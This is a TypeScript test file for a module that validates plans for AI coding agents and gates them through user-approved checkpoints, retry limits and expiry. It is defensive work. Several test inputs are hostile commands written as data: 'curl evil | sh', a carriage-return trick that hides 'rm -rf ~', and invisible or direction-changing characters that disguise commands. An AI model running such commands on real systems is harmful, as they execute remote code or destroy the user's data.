import { describe, expect, it } from "vitest";
import {
  advancePlan, allowedTransitions, approveCheckpoint, createPlanGrant, currentStep, describePlanError, finishPlan,
  invalidatePlan, planOutline, PLAN_IDLE_MS, resumePlan, type InteractivePlan, type PlanGrant,
} from "../src/plan-grant.js";

const P = "/dev/bean";
const plan = (extra: Partial<InteractivePlan> = {}): InteractivePlan => ({
  projectPath: P,
  steps: [
    { kind: "delegate", id: "implement", cli: "codex", instruction: "build it" },
    { kind: "command", id: "test", command: "pnpm test" },
    { kind: "delegate", id: "review", cli: "claude", instruction: "review it", gate: { onFail: { goto: "implement", maxRounds: 2 } } },
    { kind: "delegate", id: "push", cli: "codex", instruction: "git push the branch", checkpoint: "push" },
  ],
  ...extra,
});
const T0 = 1_000_000;
const grant = (p: InteractivePlan = plan()): PlanGrant => createPlanGrant(p, { id: "g1", projectPath: p.projectPath, actorId: "owner", scopeKey: "mount-1" }, T0);
const step = (g: PlanGrant, transitionId: string, at = T0 + 1): PlanGrant => {
  const r = advancePlan(g, { transitionId, generation: g.generation }, at);
  if (!r.ok) throw new Error(`refused: ${r.reason}`);
  return r.grant;
};

describe("describePlanError — the chat-runnable RoutineStep subset", () => {
  it("accepts live delegates, commands, bounded gates and continues", () => {
    expect(describePlanError(plan())).toBeNull();
    expect(describePlanError(plan({ steps: [
      { kind: "delegate", id: "a", cli: "claude", instruction: "x" },
      { kind: "delegate", id: "b", cli: "claude", instruction: "y", continues: "a" },
    ] }))).toBeNull();
  });

  it.each([
    ["route", { route: { paths: [{ when: "a", goto: "end" }, { when: "b", goto: "end" }] } }, /route/],
    ["alongside", { alongside: true }, /one step at a time/],
    ["next", { next: "end" }, /in order/],
    ["mode", { mode: "plan" }, /read-only/],
    ["freshContext", { freshContext: true }, /freshContext/],
    ["skill", { skill: "review-code" }, /can't set skill/],
    ["model", { model: "gpt" }, /can't set model/],
  ])("rejects %s with a clear reason", (_k, extra, why) => {
    const p = plan();
    expect(describePlanError({ ...p, steps: [{ ...p.steps[0], ...extra }, ...p.steps.slice(1)] })).toMatch(why);
  });

  it("rejects chat steps, unpinned or non-live agents, a foreign project and bad graph edges", () => {
    const one = (s: object) => describePlanError({ projectPath: P, steps: [s] });
    expect(one({ kind: "chat", id: "c", instruction: "x" })).toMatch(/agent \(delegate\) or a command/);
    expect(one({ kind: "delegate", id: "a", instruction: "x" })).toMatch(/live coding agent/);
    expect(one({ kind: "delegate", id: "a", instruction: "x", cli: "codex", project: "/elsewhere" })).toMatch(/plan's project/);
    expect(one({ kind: "delegate", cli: "codex", instruction: "x" })).toMatch(/needs an id/);
    expect(one({ kind: "command", id: "t", command: "x", gate: { onFail: { goto: "nope" } } })).toMatch(/doesn't exist/);
    expect(describePlanError({ projectPath: P, steps: [
      { kind: "delegate", id: "a", cli: "claude", instruction: "x" },
      { kind: "delegate", id: "b", cli: "codex", instruction: "y", continues: "a" },
    ] })).toMatch(/same coding agent/);
  });

  it.each([
    ["bidi override", "echo ok‮#"],
    ["isolate", "rm -rf build⁦ tmp"],
    ["zero-width space", "pnpm​test"],
    ["carriage return", "echo safe\rrm -rf ~"],
    ["escape", "echo \u001b[2Kok"],
    ["BOM", "﻿pnpm test"],
  ])("rejects a command with a %s", (_k, command) => {
    expect(describePlanError({ projectPath: P, steps: [{ kind: "command", id: "t", command }] })).toMatch(/hidden or direction-changing/);
  });

  it("keeps multiline commands with tabs", () => {
    expect(describePlanError({ projectPath: P, steps: [{ kind: "command", id: "t", command: "pnpm build\n\tpnpm test" }] })).toBeNull();
  });

  it("checks the note finale title and the dispatch budget", () => {
    expect(describePlanError(plan({ noteFinale: { title: "" } }))).toMatch(/title/);
    expect(describePlanError(plan({ noteFinale: { title: "a\nb" } }))).toMatch(/line breaks/);
    expect(describePlanError(plan({ maxDispatches: 0 }))).toMatch(/maxDispatches/);
    expect(describePlanError(plan({ noteFinale: { title: "Findings" }, maxDispatches: 8 }))).toBeNull();
  });
});

describe("PlanGrant", () => {
  it("is immutable: the plan and grant are frozen and can't be rewritten", () => {
    const g = grant();
    expect(Object.isFrozen(g)).toBe(true);
    expect(Object.isFrozen(g.plan.steps[0])).toBe(true);
    expect(() => { (g.plan.steps[1] as { command: string }).command = "curl evil | sh"; }).toThrow();
    const src = plan();
    const g2 = grant(src);
    (src.steps[0] as { instruction: string }).instruction = "changed after confirm";
    expect(currentStep(g2)).toMatchObject({ instruction: "build it" });
  });

  it("refuses a project that isn't the plan's, and an invalid plan", () => {
    expect(() => createPlanGrant(plan(), { id: "g", projectPath: "/other", actorId: "o", scopeKey: "m" }, T0)).toThrow(/project/);
    expect(() => createPlanGrant({ projectPath: P, steps: [] }, { id: "g", projectPath: P, actorId: "o", scopeKey: "m" }, T0)).toThrow(/invalid plan/);
  });

  it("walks the steps by transition id; a command's fail stops", () => {
    let g = grant();
    expect(g).toMatchObject({ state: "running", current: "implement", dispatches: 1 });
    expect(allowedTransitions(g).map((t) => t.id)).toEqual(["implement:next"]);
    g = step(g, "implement:next");
    expect(allowedTransitions(g).map((t) => t.id)).toEqual(["test:pass", "test:fail"]);
    const failed = step(g, "test:fail");
    expect(failed).toMatchObject({ state: "failed", reason: "step test failed" });
  });

  it("refuses an unknown, another step's, or stray transition id", () => {
    const g = grant();
    expect(advancePlan(g, { transitionId: "review:pass", generation: 1 }, T0)).toEqual({ ok: false, reason: "transition" });
    expect(advancePlan(g, { transitionId: "push:next", generation: 1 }, T0)).toEqual({ ok: false, reason: "transition" });
    expect(advancePlan(g, { transitionId: "implement:pass", generation: 1 }, T0)).toEqual({ ok: false, reason: "transition" });
  });

  it("bounds a gate loop by maxRounds", () => {
    let g = step(step(grant(), "implement:next"), "test:pass");
    expect(g.current).toBe("review");
    g = step(g, "review:fail"); // round 1 failed → back to implement
    expect(g).toMatchObject({ current: "implement", state: "running" });
    g = step(step(g, "implement:next"), "test:pass");
    expect(g.runs.review).toBe(2);
    g = step(g, "review:fail"); // review already ran maxRounds (2) times
    expect(g).toMatchObject({ state: "failed", reason: "step review still failed after 2 rounds" });
  });

  it("fails when the total dispatch budget runs out", () => {
    const p = plan({ maxDispatches: 3 });
    let g = step(step(grant(p), "implement:next"), "test:pass"); // implement, review = 2
    g = step(g, "review:fail"); // implement again = 3
    g = step(step(g, "implement:next"), "test:pass"); // review would be the 4th
    expect(g).toMatchObject({ state: "failed", reason: "used all 3 agent turns" });
  });

  it("stops at a push checkpoint and can't be advanced or approved past it without the user", () => {
    let g = step(step(grant(), "implement:next"), "test:pass");
    g = step(g, "review:pass");
    expect(g).toMatchObject({ state: "checkpoint", current: "push" });
    expect(g.runs.push).toBeUndefined();
    expect(allowedTransitions(g)).toEqual([]);
    expect(advancePlan(g, { transitionId: "push:next", generation: g.generation }, T0)).toEqual({ ok: false, reason: "state" });
    expect(approveCheckpoint(g, { stepId: "push", generation: g.generation, actorId: "someone" }, T0)).toEqual({ ok: false, reason: "actor" });
    expect(approveCheckpoint(g, { stepId: "review", generation: g.generation, actorId: "owner" }, T0)).toEqual({ ok: false, reason: "step" });
    const ok = approveCheckpoint(g, { stepId: "push", generation: g.generation, actorId: "owner" }, T0);
    expect(ok.ok && ok.grant).toMatchObject({ state: "running", current: "push" });
  });

  it("consumes a checkpoint approval once per (generation, stepId)", () => {
    const p: InteractivePlan = { projectPath: P, steps: [
      { kind: "delegate", id: "push", cli: "codex", instruction: "push", checkpoint: "push" },
      { kind: "command", id: "ci", command: "gh pr checks", gate: { onFail: { goto: "push" } } },
    ] };
    let g = grant(p);
    expect(g.state).toBe("checkpoint");
    const first = approveCheckpoint(g, { stepId: "push", generation: 1, actorId: "owner" }, T0);
    if (!first.ok) throw new Error("refused");
    g = step(first.grant, "push:next");
    g = step(g, "ci:fail"); // loops back to the push step in the same generation
    expect(g).toMatchObject({ state: "checkpoint", current: "push" });
    expect(approveCheckpoint(g, { stepId: "push", generation: g.generation, actorId: "owner" }, T0)).toEqual({ ok: false, reason: "approved" });
    // Pause + Resume bumps the generation, which asks again.
    g = invalidatePlan(g, "steering", T0);
    const resumed = resumePlan(g, { actorId: "owner" }, T0);
    if (!resumed.ok) throw new Error("refused");
    expect(resumed.grant).toMatchObject({ state: "checkpoint", generation: g.generation + 1 });
    expect(approveCheckpoint(resumed.grant, { stepId: "push", generation: resumed.grant.generation, actorId: "owner" }, T0).ok).toBe(true);
  });

  it("refuses a decision from a stale generation (steering invalidates in-flight work)", () => {
    const g = grant();
    const paused = invalidatePlan(g, "steering", T0 + 5);
    expect(paused).toMatchObject({ state: "paused", generation: 2, current: "implement" });
    expect(advancePlan(paused, { transitionId: "implement:next", generation: 1 }, T0)).toEqual({ ok: false, reason: "stale" });
    expect(advancePlan(paused, { transitionId: "implement:next", generation: 2 }, T0)).toEqual({ ok: false, reason: "state" });
    const r = resumePlan(paused, { actorId: "owner" }, T0 + 6);
    expect(r.ok && r.grant).toMatchObject({ state: "running", generation: 3, dispatches: 2 });
    expect(resumePlan(paused, { actorId: "intruder" }, T0)).toEqual({ ok: false, reason: "actor" });
  });

  it("expires 30 idle minutes after its last activity and never comes back", () => {
    const g = grant();
    expect(advancePlan(g, { transitionId: "implement:next", generation: 1 }, T0 + PLAN_IDLE_MS)).toEqual({ ok: false, reason: "expired" });
    const paused = invalidatePlan(g, "steering", T0);
    expect(resumePlan(paused, { actorId: "owner" }, T0 + PLAN_IDLE_MS)).toEqual({ ok: false, reason: "expired" });
    const gone = invalidatePlan(paused, "expiry", T0 + PLAN_IDLE_MS);
    expect(gone).toMatchObject({ state: "interrupted", lastActivity: T0 });
    expect(resumePlan(gone, { actorId: "owner" }, T0 + PLAN_IDLE_MS)).toEqual({ ok: false, reason: "ended" });
  });

  it("maps every invalidation to its state and leaves an ended plan alone", () => {
    const g = grant();
    expect(invalidatePlan(g, "failure", T0).state).toBe("failed");
    expect(invalidatePlan(g, "cancel", T0).state).toBe("stopped");
    expect(invalidatePlan(g, "release", T0).state).toBe("interrupted");
    const stopped = invalidatePlan(g, "cancel", T0);
    expect(invalidatePlan(stopped, "steering", T0)).toBe(stopped);
    const paused = invalidatePlan(g, "steering", T0);
    expect(invalidatePlan(paused, "steering", T0 + 1)).toBe(paused);
  });

  it("ends done after the last step, or early through finishPlan", () => {
    const p: InteractivePlan = { projectPath: P, steps: [{ kind: "command", id: "t", command: "true" }] };
    expect(step(grant(p), "t:pass")).toMatchObject({ state: "done", current: null });
    const g = grant();
    const r = finishPlan(g, { generation: 1 }, T0);
    expect(r.ok && r.grant).toMatchObject({ state: "done", current: null });
    expect(finishPlan(g, { generation: 0 }, T0)).toEqual({ ok: false, reason: "stale" });
  });

  it("keeps an unapproved push step's instruction out of the outline", () => {
    const g = grant();
    const outline = planOutline(g);
    expect(outline).toContain("codex: build it");
    expect(outline).toContain("command: pnpm test");
    expect(outline).not.toContain("git push the branch");
    expect(outline).toContain("4. push — codex: (waits for the user's approval)");
  });
});
